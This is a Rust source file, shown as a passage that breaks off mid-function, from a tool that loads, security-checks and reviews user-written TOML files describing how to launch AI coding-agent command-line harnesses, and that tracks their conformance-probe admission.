//! **A harness row from one TOML file** (`tasks/design-b8-user-rows.md`).
//!
//! A row file states what a built-in row states, as data: the argv, the environment, the
//! declaration route and body, the no-self-update switch, the approval, the turn delivery, and the
//! rest of [`HarnessSpec`]. It is read into an owned form ([`RowDto`]), checked, and converted into
//! a [`HarnessSpec`] leaked once for the process's life, which [`crate::adapter::DataAdapter`]
//! serves exactly as it serves the built-in rows whose every rule is data. The grammar a harness's
//! stream is read by is still Rust: a file names a built-in row's (`stream = "builtin:goose"`).
//!
//! # Where rows come from
//!
//! `$XDG_CONFIG_HOME/marion/harnesses/<name>.toml` (else `~/.config/marion/harnesses/`), the
//! operator's own: loaded at startup by every marion process ([`install_user_rows`]), so a node
//! launched by the supervisor, the bridge it runs and the CLI that asked all know the same rows.
//!
//! # What is refused at load
//!
//! A file is a program marion will start, so it is held to more than a built-in row: it must be
//! owned by the user running marion and writable by no one else; its name is its stem, a row name
//! ([`marion_core::harness::valid_row_name`]), and never a built-in's or a retired harness's; it
//! states `updates`; no API key and no node token ride argv (`ps` shows argv to every user), and no
//! argv literal looks like a credential; and it passes the one validator every row does
//! ([`crate::sweep::validate`]). A refusal names the file and the key.

use std::fmt;
use std::path::{Path, PathBuf};
use std::sync::RwLock;

use marion_core::harness::Harness;
use marion_core::provider::{KeyHeader, Wire};
use serde::Deserialize;

use crate::adapter::{Row, Serve};
use crate::authority::ReadOnlyMode;
use crate::containment::ContainmentRule;
use crate::env_filter::{EnvGrant, LoginEnv};
use crate::os_sandbox::{OsSandboxRule, WritePath};
use crate::profile::{ProfileCarrier, Status};
use crate::spec::{
    self, AbortVerb, Aborts, Advertised, Approval, Arg, Ask, AxesRule, Body, Boot, BootDialog,
    BootDialogs, BootSignal, CommandLine, ConfigFile, Constraint, Deliveries, DialogAnswer, Env,
    Field, HarnessSpec, IdleSignal, KeyRecipe, LiveDeclaration, McpRoute, McpRoutes, McpServers,
    ModelForm, Modes, Need, Push, ReadOnly, Readiness, Remembers, Requirement, Resume, Spelling,
    Surfaces, TokenCarrier, TokenCarriers, ToolSpelling, TurnDelivery, UpdatePolicy, Val, When,
    WireRecipe,
};
use crate::sweep::RowFault;

/// The one schema version a row file may state.
pub const SCHEMA: u32 = 1;

/// The directory the operator's own rows live in, where one resolves.
pub fn user_dir() -> Option<PathBuf> {
    let set = |k: &str| {
        std::env::var_os(k)
            .filter(|v| !v.is_empty())
            .map(PathBuf::from)
    };
    set("XDG_CONFIG_HOME")
        .or_else(|| set("HOME").map(|h| h.join(".config")))
        .map(|c| c.join("marion").join("harnesses"))
}

/// Why a row file was not loaded: the file, then what is wrong, by key where there is one.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RowFileError {
    pub path: PathBuf,
    pub faults: Vec<String>,
}

impl fmt::Display for RowFileError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{}: {}", self.path.display(), self.faults.join("; "))
    }
}

impl std::error::Error for RowFileError {}

fn refused(path: &Path, fault: impl Into<String>) -> RowFileError {
    RowFileError {
        path: path.to_path_buf(),
        faults: vec![fault.into()],
    }
}

/// **Read, check and build the row in `path`**, under `harness`, its interned name. Nothing is
/// installed: [`install_user_rows`] and `marion harness check` both start here.
pub fn build(path: &Path, harness: Harness) -> Result<&'static HarnessSpec, RowFileError> {
    owned_by_user_alone(path)?;
    let text = std::fs::read_to_string(path).map_err(|e| refused(path, e.to_string()))?;
    build_from(path, &text, harness)
}

/// [`build`] over `text`, the file's bytes as already read — so a caller that judged those bytes
/// (a repository row's trust, by their digest) builds exactly what it judged.
pub fn build_from(
    path: &Path,
    text: &str,
    harness: Harness,
) -> Result<&'static HarnessSpec, RowFileError> {
    owned_by_user_alone(path)?;
    let dto = parse(path, text)?;
    let spec = dto.into_spec(harness).map_err(|faults| RowFileError {
        path: path.to_path_buf(),
        faults,
    })?;
    let mut faults: Vec<String> = crate::sweep::validate(spec)
        .iter()
        .map(RowFault::to_string)
        .collect();
    faults.extend(security_faults(spec));
    if faults.is_empty() {
        Ok(spec)
    } else {
        Err(RowFileError {
            path: path.to_path_buf(),
            faults,
        })
    }
}

/// The file's text as a [`RowDto`]: TOML, every key known, schema [`SCHEMA`], its name its stem.
pub fn parse(path: &Path, text: &str) -> Result<RowDto, RowFileError> {
    let doc: toml::Value =
        toml::from_str(text).map_err(|e| refused(path, e.message().to_string()))?;
    // Notes are prose and keep their line breaks, and a pasted turn's `submit` is the keystroke it
    // sends; nothing else a review shows (program, argv, env, names) may hide what it says.
    let allowed = |key: &str, c: char| match key {
        "note" | "continuation" | "none" => matches!(c, '\n' | '\t'),
        "submit" => c.is_control(),
        _ => false,
    };
    if let Some((at, c)) = marion_core::text::deceptive_in_toml(&doc, &allowed) {
        return Err(refused(path, marion_core::text::deceptive_refusal(&at, c)));
    }
    let dto: RowDto = doc
        .try_into()
        .map_err(|e: toml::de::Error| refused(path, e.message().to_string()))?;
    if dto.schema != SCHEMA {
        return Err(refused(
            path,
            format!("schema: {} is not {SCHEMA}", dto.schema),
        ));
    }
    let stem = path
        .file_stem()
        .and_then(|s| s.to_str())
        .unwrap_or_default();
    if dto.name != stem {
        return Err(refused(
            path,
            format!("name: `{}` is not the file's stem `{stem}`", dto.name),
        ));
    }
    Ok(dto)
}

/// **A file marion will run a program from is the user's alone**: owned by the user running
/// marion, and writable by no group and no one else — or another account could rewrite what the
/// next launch starts.
fn owned_by_user_alone(path: &Path) -> Result<(), RowFileError> {
    use std::os::unix::fs::MetadataExt;
    let meta = std::fs::metadata(path).map_err(|e| refused(path, e.to_string()))?;
    // SAFETY: `geteuid` reads this process's effective uid and cannot fail.
    let me = unsafe { geteuid() };
    if meta.uid() != me {
        return Err(refused(
            path,
            "the file is not owned by the user running marion",
        ));
    }
    if meta.mode() & 0o022 != 0 {
        return Err(refused(
            path,
            "the file is writable by its group or by others; `chmod go-w` it",
        ));
    }
    Ok(())
}

unsafe extern "C" {
    fn geteuid() -> u32;
}

/// **What only a row read from a file is refused for**: an API key or an inline declaration on
/// argv, where `ps` shows it to every user, and an argv literal that names the node token or looks
/// like a credential.
fn security_faults(spec: &HarnessSpec) -> Vec<String> {
    let mut out = Vec::new();
    let argv = spec.argv.iter().chain(spec.pane.unwrap_or(&[]));
    for arg in argv {
        let field = match arg {
            Arg::Flag(_, f)
            | Arg::FlagEq(_, f)
            | Arg::Pair(_, _, f)
            | Arg::Each(_, f)
            | Arg::EachEq(_, f)
            | Arg::Joined(_, f)
            | Arg::Allowlist(_, f)
            | Arg::Pos(f)
            | Arg::PosIfNonEmpty(f)
            | Arg::Items(f) => Some(*f),
            _ => None,
        };
        if let Some(f @ (Field::ApiKey | Field::Pairs | Field::InlineConfig)) = field {
            out.push(format!(
                "argv: {f:?} may not ride argv, which `ps` shows to every user; put it in env"
            ));
        }
        let lits: Vec<&str> = match arg {
            Arg::Lit(l)
            | Arg::CannedLit(l)
            | Arg::Untrusted(l)
            | Arg::Disowned(l)
            | Arg::UnlessRepoMcpApproved(l)
            | Arg::FromRelease(l, _)
            | Arg::Trusted(l) => vec![l],
            Arg::Flag(l, _) | Arg::FlagEq(l, _) | Arg::Each(l, _) | Arg::EachEq(l, _) => vec![l],
            Arg::Pair(a, b, _) | Arg::Isolation(a, b) => vec![a, b],
            Arg::Joined(l, _) | Arg::Allowlist(l, _) => vec![l],
            _ => vec![],
        };
        for lit in lits {
            if looks_secret(lit) {
                out.push(format!(
                    "argv: {lit:?} looks like a credential or names the node token"
                ));
            }
        }
    }
    out
}

/// A literal that names marion's node token or has a credential's shape.
fn looks_secret(s: &str) -> bool {
    s.contains(crate::mcp_bridge::NODE_TOKEN_ENV)
        || s.starts_with("sk-")
        || s.to_ascii_lowercase().starts_with("bearer ")
        || s.starts_with("ghp_")
        || s.starts_with("AKIA")
}

/// What installing the operator's rows did: the harnesses now loaded, and each file refused.
#[derive(Debug, Default)]
pub struct Installed {
    pub loaded: Vec<(Harness, PathBuf)>,
    pub refused: Vec<RowFileError>,
}

/// **Load every row in the operator's directory**, once per process, before anything parses an
/// agent type: each file is built and, if it holds, its harness loaded and its row installed. A
/// refused file is reported and skipped; the others still load. A second call installs nothing.
pub fn install_user_rows() -> &'static Installed {
    static ONCE: std::sync::OnceLock<Installed> = std::sync::OnceLock::new();
    ONCE.get_or_init(|| user_dir().map_or_else(Installed::default, |d| install_dir(&d)))
}

/// [`install_user_rows`] over `dir`: the operator's own rows, wherever they named them.
pub fn install_dir(dir: &Path) -> Installed {
    let mut out = Installed::default();
    for path in row_files(dir) {
        let installed = std::fs::read_to_string(&path)
            .map_err(|e| refused(&path, e.to_string()))
            .and_then(|text| install_one(&path, &text, &out.loaded, Layer::User));
        match installed {
            Ok(h) => out.loaded.push((h, path)),
            Err(e) => out.refused.push(e),
        }
    }
    out
}

/// The `*.toml` files in `dir`, sorted; none where it does not exist.
pub fn row_files(dir: &Path) -> Vec<PathBuf> {
    let Ok(entries) = std::fs::read_dir(dir) else {
        return Vec::new();
    };
    let mut files: Vec<PathBuf> = entries
        .flatten()
        .map(|e| e.path())
        .filter(|p| p.extension().is_some_and(|x| x == "toml"))
        .collect();
    files.sort();
    files
}

/// **Build the row in `path` from `text` and install it**, unless a row by its name is already
/// among `loaded` (from another file: two files may not define one harness, and the refusal names
/// both) or a built-in's. The name is loaded only once its row builds, so a refused file leaves no
/// name that parses to nothing.
pub fn install_one(
    path: &Path,
    text: &str,
    loaded: &[(Harness, PathBuf)],
    layer: Layer,
) -> Result<Harness, RowFileError> {
    let stem = path
        .file_stem()
        .and_then(|s| s.to_str())
        .unwrap_or_default();
    if let Some((_, other)) = loaded.iter().find(|(h, _)| h.as_str() == stem) {
        return Err(refused(
            path,
            format!("name: `{stem}` is already defined by {}", other.display()),
        ));
    }
    // Refused before a byte is built where the name cannot be a row's.
    let harness = match Harness::named(stem) {
        Some(h) if !h.is_builtin() && !marion_core::harness::RETIRED.contains(&stem) => h,
        _ => {
            let why = Harness::load(stem).map_or_else(|e| e.to_string(), |_| String::new());
            return Err(refused(path, format!("name: {why}")));
        }
    };
    let spec = build_from(path, text, harness)?;
    Harness::load(stem).map_err(|e| refused(path, format!("name: {e}")))?;
    crate::adapter::install(Box::leak(Box::new(Row {
        spec,
        serve: Serve::Data,
    })));
    SOURCES.write().unwrap_or_else(|e| e.into_inner()).push((
        harness,
        Source {
            path: path.to_path_buf(),
            layer,
            sha256: crate::sha256_hex(text.as_bytes()),
        },
    ));
    Ok(harness)
}

/// Whose a row file is: the operator's own directory, or a repository's (loaded only trusted).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Layer {
    User,
    Repo,
}

/// **Where a loaded row came from**: its file, whose it is, and the digest of the bytes it was
/// built from — so doctor can say when the file has changed since.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Source {
    pub path: PathBuf,
    pub layer: Layer,
    pub sha256: String,
}

static SOURCES: RwLock<Vec<(Harness, Source)>> = RwLock::new(Vec::new());

/// The file `h`'s row was loaded from; `None` for a built-in and for a name no file loaded.
pub fn source(h: Harness) -> Option<Source> {
    SOURCES
        .read()
        .unwrap_or_else(|e| e.into_inner())
        .iter()
        .find(|(n, _)| *n == h)
        .map(|(_, s)| s.clone())
}

/// **The strategies a row declares it has none of**, each with the row's own note: what marion
/// cannot do on this harness, as the row states it rather than as a probe found it.
pub fn declared_none(spec: &HarnessSpec) -> Vec<(&'static str, &'static str)> {
    let mut out = Vec::new();
    if let UpdatePolicy::None { note } = spec.updates {
        out.push(("updates", note));
    }
    if let TurnDelivery::None { note } = spec.delivery.headless {
        out.push(("headless delivery", note));
    }
    if let TurnDelivery::None { note } = spec.delivery.interactive {
        out.push(("interactive delivery", note));
    }
    out
}

/// **The probes a row loaded from a file must pass** before marion calls it admitted: it answers
/// its version, launches, calls marion's tools, and is approved headless — or, for a row that
/// declares [`Approval::ApproveAll`], P-approval is unsupported by that declaration. Every other
/// probe must pass or be unsupported by the row's own declaration. Admission is advice: a launch
/// never waits on it.
pub const ADMISSION: &[&str] = &["P-version", "P-launch", "P-tools", "P-approval"];

/// **The probes a row with no canned launch must pass**: the ones that need no model, since
/// nothing else of it can run on marion's canned provider. P-version and P-handshake (an ACP
/// agent's protocol, held to its verified release's capabilities) must pass.
pub const USAGE_FREE_ADMISSION: &[&str] = &["P-version", "P-handshake"];

/// **Whether `probes` admit a row with no canned launch**, on [`USAGE_FREE_ADMISSION`]: each of
/// those `PASS`, and no other probe `FAIL`. The reasons it does not, else.
pub fn admits_usage_free(probes: &[(String, String)]) -> Result<(), Vec<String>> {
    let word = |p: &str| {
        probes
            .iter()
            .find(|(n, _)| n == p)
            .map_or("NOT RUN", |(_, w)| w.as_str())
    };
    let mut why: Vec<String> = USAGE_FREE_ADMISSION
        .iter()
        .filter(|p| word(p) != "PASS")
        .map(|p| format!("{p} {} (must PASS)", word(p)))
        .collect();
    why.extend(
        probes
            .iter()
            .filter(|(n, w)| !USAGE_FREE_ADMISSION.contains(&n.as_str()) && w == "FAIL")
            .map(|(n, w)| format!("{n} {w}")),
    );
    if why.is_empty() { Ok(()) } else { Err(why) }
}

/// **The state directory this machine's conformance records live under**: where the battery
/// writes them and where the test gate and `doctor` read them, so the three cannot disagree.
///
/// marion's own rule ([`marion_core::paths::state_dir_from`]), so `MARION_STATE_DIR` and
/// `XDG_STATE_HOME` move it as they move every marion process's state, with one difference:
/// `HOME` is the account's home from the password database, never `$HOME`. A test binary may
/// rewrite `$HOME` process-wide for the harness it drives (`token_off_argv` does, so codex reads
/// a scratch config), and the gate decides on its first call, which can come after that rewrite.
/// Read through `$HOME`, the record is then looked for under the scratch home and a release this
/// machine admitted is refused.
pub fn conformance_state() -> Option<PathBuf> {
    conformance_state_from(|k| std::env::var(k).ok(), account_home())
}

/// [`conformance_state`] over `var` and an account home passed in, so it is testable. With no
/// account home (no password entry), `$HOME` is all there is.
pub fn conformance_state_from(
    var: impl Fn(&str) -> Option<String>,
    account_home: Option<PathBuf>,
) -> Option<PathBuf> {
    let home = account_home.map(|h| h.to_string_lossy().into_owned());
    marion_core::paths::state_dir_from(None, |k| match k {
        "HOME" => home.clone().or_else(|| var(k)),
        _ => var(k),
    })
}

/// This process's account's home directory, from the password database rather than `$HOME`.
/// `None` for a uid with no entry (`docker run --user N`) or one too long for the buffer.
pub fn account_home() -> Option<PathBuf> {
    use std::ffi::CStr;
    use std::os::unix::ffi::OsStrExt;
    let mut buf = vec![0 as libc::c_char; 16 * 1024];
    // SAFETY: an all-zero `passwd` is a valid out-parameter; `getpwuid_r` fills it with pointers
    // into `buf`, which outlives every read of them below.
    let mut pwd: libc::passwd = unsafe { std::mem::zeroed() };
    let mut found: *mut libc::passwd = std::ptr::null_mut();
    let rc = unsafe {
        libc::getpwuid_r(
            libc::getuid(),
            &mut pwd,
            buf.as_mut_ptr(),
            buf.len(),
            &mut found,
        )
    };
    if rc != 0 || found.is_null() || pwd.pw_dir.is_null() {
        return None;
    }
    // SAFETY: non-null, NUL-terminated, and pointing into `buf`.
    let dir = unsafe { CStr::from_ptr(pwd.pw_dir) };
    let dir = PathBuf::from(std::ffi::OsStr::from_bytes(dir.to_bytes()));
    (!dir.as_os_str().is_empty()).then_some(dir)
}

/// Where a row's last conformance result is kept: `<state>/conformance/<name>-<version>.json`.
pub fn admission_path(state: &Path, name: &str, version: &str) -> PathBuf {
    state
        .join("conformance")
        .join(format!("{name}-{version}.json"))
}

/// **Whether `probes` (each probe's name and its verdict's word) admit `spec`'s row**: every
/// [`ADMISSION`] probe `PASS` (P-approval `UNSUPPORTED` too where the row declares approve-all),
/// every other `PASS` or `UNSUPPORTED`. The reasons it does not, else.
pub fn admits(spec: &HarnessSpec, probes: &[(String, String)]) -> Result<(), Vec<String>> {
    let approve_all = matches!(spec.approval, Approval::ApproveAll { .. });
    let word = |p: &str| {
        probes
            .iter()
            .find(|(n, _)| n == p)
            .map_or("NOT RUN", |(_, w)| w.as_str())
    };
    let mut why: Vec<String> = ADMISSION
        .iter()
        .filter(|p| {
            let w = word(p);
            w != "PASS" && !(approve_all && **p == "P-approval" && w == "UNSUPPORTED")
        })
        .map(|p| format!("{p} {} (must PASS)", word(p)))
        .collect();
    why.extend(
        probes
            .iter()
            .filter(|(n, w)| !ADMISSION.contains(&n.as_str()) && w != "PASS" && w != "UNSUPPORTED")
            .map(|(n, w)| format!("{n} {w}")),
    );
    if why.is_empty() { Ok(()) } else { Err(why) }
}

/// **Whether `probes` admit a newer release of a row marion verified**, judged against
/// `verified`, the cells the newest verified release scored: every probe that passed there must
/// pass now. The verified release is the bar because it is what the suites ran green on — a probe
/// it did not pass either (opencode's P-errors, claude's P-tui in the committed matrix) is not
/// held against the newer one, and [`admits`]'s fixed four would refuse such a row forever. The
/// regressions, each as `<probe> PASS -> <now>`, else.
pub fn admits_newer(
    probes: &[(String, String)],
    verified: &[(String, String)],
) -> Result<(), Vec<String>> {
    let why: Vec<String> = verified
        .iter()
        .filter(|(_, was)| was == "PASS")
        .filter_map(|(p, _)| {
            let now = probes
                .iter()
                .find(|(n, _)| n == p)
                .map_or("NOT RUN", |(_, w)| w.as_str());
            (now != "PASS").then(|| format!("{p} PASS -> {now}"))
        })
        .collect();
    if why.is_empty() { Ok(()) } else { Err(why) }
}

/// **What this machine's conformance record says about one installed binary** at one version —
/// the verdict [`admits`] or [`admits_newer`] reached when the battery last ran against it, or why there is none to go
/// by. Read by the test gate (a version newer than the row's `verified` list is admitted on it),
/// doctor and the canary's drift report, so all three say the same thing.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Admission {
    /// The battery ran against this exact binary and admitted it.
    Admitted,
    /// The battery ran against this exact binary and did not admit it: the verdict's reasons.
    Refused(Vec<String>),
    /// No readable record for this row at this version.
    NeverRun,
    /// A record for this version exists, but for another binary: its digest differs, or it
    /// recorded none. A shell stub that prints a harness's version is a real shape in this repo.
    OtherBinary,
}

impl Admission {
    /// One clause a diagnosis or a doctor line carries, ending in the command that refreshes the
    /// record wherever one is worth running.
    pub fn describe(&self, name: &str, version: &str) -> String {
        let run = format!("scripts/conformance.sh --harness {name}");
        match self {
            Admission::Admitted => format!("conformance admitted {name} {version}"),
            Admission::Refused(why) => format!(
                "conformance did NOT admit {name} {version}: {}",
                why.join("; ")
            ),
            Admission::NeverRun => {
                format!("conformance never ran against {name} {version}; {run}")
            }
            Admission::OtherBinary => {
                format!("the conformance record for {name} {version} is for another binary; {run}")
            }
        }
    }
}

/// **The conformance verdict for `binary`, reporting `version`, on the row named `name`**, read
/// from [`admission_path`]. The binary is hashed only once a record for the version exists, so a
/// version never probed costs one failed open.
pub fn admission_for(state: &Path, name: &str, version: &str, binary: &Path) -> Admission {
    let Some(record) = std::fs::read_to_string(admission_path(state, name, version))
        .ok()
        .and_then(|t| serde_json::from_str::<serde_json::Value>(&t).ok())
    else {
        return Admission::NeverRun;
    };
    let recorded = record["binary_sha256"].as_str();
    if recorded.is_none() || recorded != crate::file_sha256(binary).ok().as_deref() {
        return Admission::OtherBinary;
    }
    if record["admitted"] == serde_json::Value::Bool(true) {
        Admission::Admitted
    } else {
        Admission::Refused(
            record["why"]
                .as_array()
                .map(|a| {
                    a.iter()
                        .filter_map(|w| w.as_str().map(String::from))
                        .collect()
                })
                .unwrap_or_default(),
        )
    }
}

/// The file `program` resolves to on `path` (a `PATH`-shaped list): the first directory holding
/// it, with every symlink followed, so a record names the release and not the launcher symlink an
/// updater repoints.
///
/// Its digest is what a record is keyed on, and it is only as strong as that file: for a single
/// executable (claude's, codex's standalone release) it is the release; for an npm package it is
/// the package's entry script, not the native optional dependency or transitive modules it loads.
/// It tells this machine's binaries apart — a stub from the real thing, one install from another —
/// and says nothing about the bytes another machine installs for the same version.
pub fn binary_on_path(program: &str, path: &std::ffi::OsStr) -> Option<PathBuf> {
    std::env::split_paths(path)
        .map(|d| d.join(program))
        .find(|p| p.is_file())
        .and_then(|p| p.canonicalize().ok())
}

/// Where a repository's rows live: `<repo>/.marion/harnesses/`.
pub fn repo_dir(repo: &Path) -> PathBuf {
    repo.join(".marion").join("harnesses")
}

/// Whether `path` is a repository's row file: `.marion/harnesses/<name>.toml`.
pub fn is_repo_row(path: &Path) -> bool {
    path.extension().is_some_and(|x| x == "toml")
        && path
            .parent()
            .is_some_and(|d| d.ends_with(Path::new(".marion").join("harnesses")))
}

/// **What a row runs, in lines a person reads before trusting it**: the program, how a headless
/// node is approved and how the harness is kept from updating itself, as `spec` builds them, then
/// **every key `text` sets**, one `path = value` line each — the documents it writes, both argvs,
/// every variable and its value, the keystrokes it sends, the login variables it may read. A
/// review that shows a summary hides whatever the summary leaves out; the file is the whole of
/// what the row does, since every key is known ([`RowDto`]). Strings are quoted with `"` and `\`
/// escaped and every [`marion_core::text::is_deceptive`] character spelled, so a control reads as
/// its escape and a literal backslash cannot pass for one; an argv is a list of quoted arguments.
pub fn describe(spec: &HarnessSpec, text: &str) -> Vec<String> {
    let mut lines = vec![
        format!("program: {}", quoted(spec.program.unwrap_or("?"))),
        format!("approval: {:?}", spec.approval),
        format!("updates: {:?}", spec.updates),
        "every key the file sets:".to_string(),
    ];
    match toml::from_str::<toml::Value>(text) {
        Ok(doc) => every_key(&doc, "", &mut lines),
        Err(e) => lines.push(format!(
            "(the file does not parse: {})",
            quoted(e.message())
        )),
    }
    lines
        .into_iter()
        .map(|l| marion_core::text::visible(&l).into_owned())
        .collect()
}

/// `s` as a reviewed string: in `"`, with `\` and `"` escaped, then every deceptive character
/// spelled as its escape.
fn quoted(s: &str) -> String {
    let escaped = s.replace('\\', "\\\\").replace('"', "\\\"");
    format!("\"{}\"", marion_core::text::visible(&escaped))
}

/// One `path = value` line per leaf of `v`. An array of plain values (strings, numbers, inline
/// tables of them) is one line, its items quoted one by one; any other array is one entry per
/// item, `path[i]`.
fn every_key(v: &toml::Value, path: &str, out: &mut Vec<String>) {
    let scalars = |v: &toml::Value| match v {
        toml::Value::Table(_) => false,
        toml::Value::Array(a) => a
            .iter()
            .all(|x| !matches!(x, toml::Value::Table(_) | toml::Value::Array(_))),
        _ => true,
    };
    // An argv item (`"resume"`, `{ lit = "--yolo" }`, `{ flag = ["-p", "prompt"] }`) is plain;
    // an env row, whose `val` is a table of its own, is not.
    let flat = |v: &toml::Value| match v {
        toml::Value::Table(t) => t.values().all(scalars),
        v => scalars(v),
    };
    match v {
        toml::Value::Table(t) => {
            for (k, x) in t {
                let at = if path.is_empty() {
                    k.clone()
                } else {
                    format!("{path}.{k}")
                };
                every_key(x, &at, out);
            }
        }
        toml::Value::Array(a) if !a.iter().all(flat) => {
            for (i, x) in a.iter().enumerate() {
                every_key(x, &format!("{path}[{i}]"), out);
            }
        }
        v => out.push(format!("{path} = {}", inline(v))),
    }
}

/// A value on one line: strings [`quoted`], tables `{k = v, …}`, arrays `[a, b]`.
fn inline(v: &toml::Value) -> String {
    match v {
        toml::Value::String(s) => quoted(s),
        toml::Value::Array(a) => {
            let items: Vec<String> = a.iter().map(inline).collect();
            format!("[{}]", items.join(", "))
        }
        toml::Value::Table(t) => {
            let items: Vec<String> = t
                .iter()
                .map(|(k, x)| format!("{k} = {}", inline(x)))
                .collect();
            format!("{{{}}}", items.join(", "))
        }
        toml::Value::Integer(i) => i.to_string(),
        toml::Value::Float(f) => f.to_string(),
        toml::Value::Boolean(b) => b.to_string(),
        toml::Value::Datetime(d) => d.to_string(),
    }
}

// ---------------------------------------------------------------------------------- leaking

fn leak(s: String) -> &'static str {
    Box::leak(s.into_boxed_str())
}

fn leak_all<T>(v: Vec<T>) -> &'static [T] {
    Box::leak(v.into_boxed_slice())
}

fn leak_strs(v: Vec<String>) -> &'static [&'static str] {
    leak_all(v.into_iter().map(leak).collect())
}

fn leak_opt(s: Option<String>) -> Option<&'static str> {
    s.map(leak)
}

// ---------------------------------------------------------------------------------- the file

/// A row file as TOML states it. Every key known (`deny_unknown_fields`), kebab-case.
#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields, rename_all = "kebab-case")]
pub struct RowDto {
    pub schema: u32,
    pub name: String,
    /// `cli`: a harness launched with a command line. `acp` rows are a later schema.
    pub kind: Kind,
    pub program: String,
    #[serde(default)]
    pub vendor: Option<String>,
    pub note: String,
    pub writes_without_grant: bool,
    pub surfaces: SurfacesDto,
    pub version: VersionDto,
    pub argv: Vec<ArgDto>,
    #[serde(default)]
    pub pane: Option<Vec<ArgDto>>,
    #[serde(default)]
    pub env: Vec<EnvDto>,
    /// `builtin:<row>`: the stream grammar of a built-in row.
    pub stream: String,
    /// `[verb, native]` pairs, in order.
    #[serde(default)]
    pub tools: Vec<(String, String)>,
    /// Verbs whose grant already reads, for a row with no `read` of its own
    /// ([`HarnessSpec::read_granted_by`]).
    #[serde(default)]
    pub read_granted_by: Vec<String>,
    pub spelling: ToolSpellingDto,
    pub mcp: McpRoutesDto,
    #[serde(default)]
    pub declaration: Option<DeclarationDto>,
    #[serde(default)]
    pub files: Vec<ConfigFileDto>,
    #[serde(default)]
    pub overlay_documents: Vec<(String, String)>,
    #[serde(default)]
    pub repo_config: Vec<String>,
    pub login_env: LoginEnvDto,
    pub token: TokenCarriersDto,
    pub constraint: ConstraintDto,
    #[serde(default)]
    pub resume: Option<ResumeDto>,
    /// [`HarnessSpec::prompt_specials`]: each a single character.
    #[serde(default)]
    pub prompt_specials: Vec<char>,
    pub updates: UpdatePolicyDto,
    pub boot: BootDto,
    #[serde(default)]
    pub push: PushDto,
    pub approval: ApprovalDto,
    pub read_only: ReadOnlyDto,
    #[serde(default)]
    pub client_name: Option<String>,
    #[serde(default)]
    pub stderr_boilerplate: Vec<String>,
    pub delivery: DeliveriesDto,
    pub abort: AbortsDto,
    pub boot_dialogs: BootDialogsDto,
    #[serde(default)]
    pub wires: Vec<WireRecipeDto>,
    #[serde(default)]
    pub profile: Option<ProfileDto>,
    #[serde(default)]
    pub requires: Vec<RequirementDto>,
    pub axes: AxesDto,
    #[serde(default)]
    pub model: ModelFormDto,
    #[serde(default)]
    pub readiness: ReadinessDto,
    #[serde(default)]
    pub advertised: AdvertisedDto,
    pub containment: ContainmentDto,
    pub os_sandbox: OsSandboxDto,
    #[serde(default)]
    pub read_only_modes: Vec<ReadOnlyModeDto>,
}

#[derive(Debug, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum Kind {
    Cli,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum SurfacesDto {
    LaunchOnly,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct VersionDto {
    pub verified: Vec<String>,
}

#[derive(Debug, Deserialize, Clone, Copy)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum FieldDto {
    Cwd,
    ConfigDir,
    Model,
    Prompt,
    Tools,
    Allowed,
    Mode,
    McpConfig,
    BaseUrl,
    BaseUrlRoot,
    ApiKey,
    Title,
    Resume,
    ProfileDir,
}

impl FieldDto {
    fn field(self) -> Field {
        match self {
            FieldDto::Cwd => Field::Cwd,
            FieldDto::ConfigDir => Field::ConfigDir,
            FieldDto::Model => Field::Model,
            FieldDto::Prompt => Field::Prompt,
            FieldDto::Tools => Field::Tools,
            FieldDto::Allowed => Field::Allowed,
            FieldDto::Mode => Field::Mode,
            FieldDto::McpConfig => Field::McpConfig,
            FieldDto::BaseUrl => Field::BaseUrl,
            FieldDto::BaseUrlRoot => Field::BaseUrlRoot,
            FieldDto::ApiKey => Field::ApiKey,
            FieldDto::Title => Field::Title,
            FieldDto::Resume => Field::Resume,
            FieldDto::ProfileDir => Field::ProfileDir,
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "kebab-case", rename_all_fields = "kebab-case")]
pub enum ArgDto {
    Lit(String),
    Flag(String, FieldDto),
    FlagEq(String, FieldDto),
    Pair(String, String, FieldDto),
    Each(String, FieldDto),
    EachEq(String, FieldDto),
    Joined(String, FieldDto),
    Allowlist(String, FieldDto),
    Pos(FieldDto),
    PosIfNonEmpty(FieldDto),
    Items(FieldDto),
    Resume,
    Isolation(String, String),
    CannedLit(String),
    Untrusted(String),
    Disowned(String),
    RefuseUntrusted,
    RefuseUntrustedAnyAuth,
    Trusted(String),
    UnlessRepoMcpApproved(String),
    FromRelease(String, (u64, u64, u64)),
}

impl ArgDto {
    fn arg(self) -> Arg {
        match self {
            ArgDto::Lit(l) => Arg::Lit(leak(l)),
            ArgDto::Flag(f, x) => Arg::Flag(leak(f), x.field()),
            ArgDto::FlagEq(f, x) => Arg::FlagEq(leak(f), x.field()),
            ArgDto::Pair(a, b, x) => Arg::Pair(leak(a), leak(b), x.field()),
            ArgDto::Each(f, x) => Arg::Each(leak(f), x.field()),
            ArgDto::EachEq(f, x) => Arg::EachEq(leak(f), x.field()),
            ArgDto::Joined(f, x) => Arg::Joined(leak(f), x.field()),
            ArgDto::Allowlist(f, x) => Arg::Allowlist(leak(f), x.field()),
            ArgDto::Pos(x) => Arg::Pos(x.field()),
            ArgDto::PosIfNonEmpty(x) => Arg::PosIfNonEmpty(x.field()),
            ArgDto::Items(x) => Arg::Items(x.field()),
            ArgDto::Resume => Arg::Resume,
            ArgDto::Isolation(a, b) => Arg::Isolation(leak(a), leak(b)),
            ArgDto::CannedLit(l) => Arg::CannedLit(leak(l)),
            ArgDto::Untrusted(l) => Arg::Untrusted(leak(l)),
            ArgDto::Disowned(l) => Arg::Disowned(leak(l)),
            ArgDto::RefuseUntrusted => Arg::RefuseUntrusted,
            ArgDto::RefuseUntrustedAnyAuth => Arg::RefuseUntrustedAnyAuth,
            ArgDto::Trusted(l) => Arg::Trusted(leak(l)),
